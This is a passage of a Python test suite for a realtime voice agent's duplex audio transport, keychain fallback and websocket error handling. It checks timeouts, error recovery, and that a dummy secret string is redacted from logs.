        await transport.send(1, 1, 0, b"aa")
        await started.wait()
        peer0 = peers[0]
        peer0.events.pop()  # Drop session.updated so handshake hangs.
        advance(0.3)
        await peer0.waiting.wait()
        advance(2.0)
        await asyncio.sleep(0)
        assert not peer0.closed, "5.0s timeout must not expire at 2.3s"
        advance(2.7)
        await peer0.closed_event.wait()

        # 2. Next turn (2, 2) arrives directly without calling send/commit on dead (1, 1):
        #    must clear failed _turn and succeed rather than permanently failing with inactive turn!
        started.clear()
        await transport.send(2, 2, 0, b"bb")
        await started.wait()
        advance(0.3)
        await peers[1].appended.wait()
        assert peers[1].audio == b"bb"
        await transport.close()

    try:
        run_virtual(run)
    finally:
        context.store.close()


def test_qwen_duplex_send_waits_for_draining_and_catches_audio_gate_error(monkeypatch, caplog):
    emitted: list[tuple[str, dict]] = []

    async def run():
        s = Session(Config(provider="fake", decider="fake"))
        try:

            async def fake_emit(kind, **data):
                emitted.append((kind, data))

            s.emit = fake_emit
            adapter = wire.QwenRealtimeAdapter("test")
            agent = QwenDirectLiveAgent(s, adapter=adapter)
            duplex = agent.duplex
            assert duplex is not None
            assert duplex.transport._handshake_timeout_s == 5.0

            # 1. send() awaits self.draining cleanly before opening the next turn.
            drained = asyncio.Event()
            release_drain = asyncio.Event()

            async def fake_drain():
                await release_drain.wait()
                drained.set()

            duplex.draining = asyncio.create_task(fake_drain())
            sent_calls: list[tuple[int, int, int, bytes]] = []

            async def fake_send(epoch, uid, start, pcm):
                assert drained.is_set(), "send must wait for draining before sending next turn"
                sent_calls.append((epoch, uid, start, pcm))

            duplex.transport.send = fake_send  # type: ignore[method-assign]
            speech = Speech(authority=("a",), key=(1, "7"), onset=0.0, busy=False)

            async def trigger_release():
                await asyncio.sleep(0.02)
                release_drain.set()

            asyncio.create_task(trigger_release())
            await duplex.send(speech, b"\x00\x01" * 16)
            assert duplex.draining is None and len(sent_calls) == 1

            # 2. AudioGate inference crash is caught, logged, emits recoverable error, and does not kill session.
            def explode(*args, **kwargs):
                raise RuntimeError("onnx runtime boom sk-secret1234567890abcdef")

            monkeypatch.setattr(duplex.gate, "feed_packet", explode)
            with caplog.at_level(logging.WARNING, logger="freefall.live.qwen_duplex"):
                duplex.feed(b"\x00\x00" * 320, seq=1, ts=1.0)
                await asyncio.gather(*duplex.cleanup, return_exceptions=True)
            assert agent.stats["last_error"] == "RuntimeError"
            assert any(k == "error" and d.get("code") == "audio_gate_error" for k, d in emitted)
            log_text = "\n".join(r.getMessage() for r in caplog.records)
            assert "duplex_audio_gate_error" in log_text
            assert "sk-secret1234567890abcdef" not in log_text
            await agent.close()
        finally:
            s.tasks.close()

    asyncio.run(run())


def test_qwen_direct_does_not_clear_live_audio_before_strategy_confirms(monkeypatch):
    async def run():
        s = Session(Config(provider="fake", decider="fake"))
        try:
            s.owner = True
            s.mode = "drive"
            s.modes.add("drive")
            buf = io.BytesIO()
            Image.new("RGB", (128, 96), "white").save(buf, "JPEG")
            s.media(HEADER.pack(1, 1.0, 1) + buf.getvalue())

            adapter = wire.QwenRealtimeAdapter("test")
            clear_calls = []

            async def fail_clear():
                clear_calls.append(1)

            adapter.clear_live_audio = fail_clear  # type: ignore[method-assign]
            agent = QwenDirectLiveAgent(s, adapter=adapter)
            retire_reasons: list[str] = []
            orig_retire = agent.duplex.retire

            def spy_retire(reason, *, preserve_goal=True):
                retire_reasons.append(reason)
                return orig_retire(reason, preserve_goal=preserve_goal)

            agent.duplex.retire = spy_retire  # type: ignore[method-assign]

            # Case 1: strategy candidate does NOT confirm takeover -> must NOT call clear_live_audio or retire!
            s.live_strategy_options = lambda _text: ["merge_2048"]  # type: ignore[attr-defined]
            s.try_live_strategy = AsyncMock(return_value=None)  # type: ignore[attr-defined]

            async def fake_stream(kwargs, authority):
                yield "done ok\n"

            agent.duplex.stream = fake_stream  # type: ignore[method-assign]
            await agent._run_utterance(
                b"\x00\x01" * 320,
                prestreamed_audio=True,
                local_transcript="玩一下 2048",
            )
            assert clear_calls == []
            assert "live_strategy" not in retire_reasons

            # Case 2: strategy DOES confirm takeover -> retires via duplex.retire("live_strategy"), never raw clear.
            s.try_live_strategy = AsyncMock(return_value="done")  # type: ignore[attr-defined]
            await agent._run_utterance(
                b"\x00\x01" * 320,
                prestreamed_audio=True,
                local_transcript="玩一下 2048",
            )
            assert clear_calls == []
            assert "live_strategy" in retire_reasons
            await agent.close()
        finally:
            s.tasks.close()

    asyncio.run(run())


def test_keychain_non_44_raises_and_qwen_direct_degrades_cleanly_to_memory_only(tmp_path, monkeypatch, caplog):
    monkeypatch.delenv("SKYDIVE_MEMORY_KEY", raising=False)
    monkeypatch.setattr("pathlib.Path.home", lambda: tmp_path)
    monkeypatch.setattr(sys, "platform", "darwin")

    # Non-44 (e.g. rc=36 locked, rc=128 denied, rc=None timeout) raises KeychainUnavailableError, never writes file.
    for rc in (36, 128, None):

        def _runner(argv, *, _rc=rc, **kwargs):
            if _rc is None:
                raise subprocess.TimeoutExpired(argv, 10)
            return subprocess.CompletedProcess(argv, _rc, stdout="", stderr="locked")

        with pytest.raises(KeychainUnavailableError) as exc_info:
            load_or_create_local_key(use_keychain=True, keychain_service="com.starixs.Test", security_runner=_runner)
        assert exc_info.value.returncode == rc
    assert not (tmp_path / ".local" / "share" / "stardive" / ".skydive_mem.key").exists()

    # QwenDirectLiveAgent catches KeychainUnavailableError at startup and degrades cleanly to `:memory:`.
    monkeypatch.setattr(
        "freefall.skydive.context.load_or_create_local_key",
        lambda *a, **kw: (_ for _ in ()).throw(KeychainUnavailableError("keychain locked", returncode=36)),
    )
    data_dir = tmp_path / "data"
    data_dir.mkdir()
    s = Session(Config(provider="fake", decider="fake", data_dir=str(data_dir)))
    try:
        s.owner = True
        s.set_memory("", enabled=True)
        assert s.memory_on is True
        with caplog.at_level(logging.WARNING, logger="freefall.live.qwen_direct"):
            agent = QwenDirectLiveAgent(s, adapter=wire.QwenRealtimeAdapter("test"))
        assert agent._managed_disk_db is False
        assert agent.context.store.path == ":memory:"
        assert not (data_dir / "fastbrain-memory.sqlite").exists()
        assert any("fastbrain_memory_degraded_to_ram" in r.getMessage() for r in caplog.records)

        # Mid-session upgrade attempt while Keychain stays locked also degrades cleanly without crashing.
        caplog.clear()
        with caplog.at_level(logging.WARNING, logger="freefall.live.qwen_direct"):
            agent._maybe_upgrade_to_managed_disk()
        assert agent._managed_disk_db is False
        assert agent.context.store.path == ":memory:"
        assert any("fastbrain_memory_upgrade_skipped" in r.getMessage() for r in caplog.records)
        asyncio.run(agent.close())
    finally:
        s.tasks.close()


def test_hub_websocket_logs_redacted_structured_errors(caplog):
    hub = Hub(Config(provider="fake", decider="fake"))

    class FakeWS:
        def __init__(self, messages: list[str]):
            self.request = SimpleNamespace(path="/v1/session")
            self._messages = list(messages)
            self.closed: list[tuple[int, str]] = []
            self.sent: list[str] = []

        async def recv(self):
            return self._messages.pop(0)

        async def send(self, text):
            self.sent.append(text)

        async def close(self, code=1000, reason=""):
            self.closed.append((code, reason))

        def __aiter__(self):
            return self

        async def __anext__(self):
            if not self._messages:
                raise StopAsyncIteration
            return self._messages.pop(0)

    async def run():
        # 1. Invalid session.create logs ws_handshake_error.
        ws_bad = FakeWS(["{not json sk-secret1234567890abcdef"])
        await hub.websocket(ws_bad)
        assert ws_bad.closed == [(1008, "invalid session.create")]

        # 2. Malformed runtime message logs ws_receive_error with session_id, op, exc_type.
        ws_ok = FakeWS(
            [
                json.dumps({"type": "session.create", "data": {"mode": "drive", "modes": ["drive"]}}),
                json.dumps({"type": "input.text.append", "data": "not-a-dict"}),
            ]
        )
        await hub.websocket(ws_ok)
        assert any(json.loads(m).get("type") == "error" for m in ws_ok.sent)

    with caplog.at_level(logging.WARNING, logger="freefall.server"):
        asyncio.run(run())
    text = "\n".join(r.getMessage() for r in caplog.records)
    assert "ws_handshake_error" in text and "exc_type=JSONDecodeError" in text
    assert "ws_receive_error" in text and "op=input.text.append" in text
    assert "sk-secret1234567890abcdef" not in text


def test_qwen_duplex_send_times_out_stuck_draining_and_retires(caplog):
    async def run():
        s = Session(Config(provider="fake", decider="fake"))
        try:
            adapter = wire.QwenRealtimeAdapter("test")
            agent = QwenDirectLiveAgent(s, adapter=adapter)
            duplex = agent.duplex
            assert duplex is not None
            never = asyncio.Event()

            async def stuck_drain():
                await never.wait()

            # Use the REAL duplex.retire (no manual cancel in a spy) to verify timeout cancels draining cleanly.
            stuck = asyncio.create_task(stuck_drain())
            duplex.draining = stuck
            with caplog.at_level(logging.WARNING, logger="freefall.live.qwen_duplex"):
                async with asyncio.timeout(1.0):
                    await duplex._drain_before_send(timeout_s=0.02)
            assert duplex.draining is None
            assert stuck.cancelled()
            assert any("duplex_drain_timeout" in r.getMessage() for r in caplog.records)

            # First AudioGate error is never throttled even when monotonic clock starts near 0.0.
            assert duplex._last_gate_error_at < 0
            await agent.close()
        finally:
            s.tasks.close()

    asyncio.run(run())


def test_qwen_direct_local_fast_lane_retires_via_duplex_not_raw_clear():
    async def run():
        s = Session(Config(provider="fake", decider="fake"))
        try:
            s.owner = True
            s.mode = "drive"
            s.modes.add("drive")
            buf = io.BytesIO()
            Image.new("RGB", (128, 96), "white").save(buf, "JPEG")
            s.media(HEADER.pack(1, 1.0, 1) + buf.getvalue())
            s.live_act = AsyncMock(return_value=["scroll 64 48 0 360 (ok)"])  # type: ignore[method-assign]

            adapter = wire.QwenRealtimeAdapter("test")
            clear_calls: list[int] = []

            async def spy_clear():
                clear_calls.append(1)

            adapter.clear_live_audio = spy_clear  # type: ignore[method-assign]
            agent = QwenDirectLiveAgent(s, adapter=adapter)
            retire_reasons: list[str] = []
            orig_retire = agent.duplex.retire

            def spy_retire(reason, *, preserve_goal=True):
                retire_reasons.append(reason)
                return orig_retire(reason, preserve_goal=preserve_goal)

            agent.duplex.retire = spy_retire  # type: ignore[method-assign]
            handled = await agent._try_local_fast_lane("往下滚", prestreamed_audio=True)
            assert handled is True
            assert clear_calls == []
            assert "local_fast_lane" in retire_reasons
            await agent.close()
        finally:
            s.tasks.close()

    asyncio.run(run())
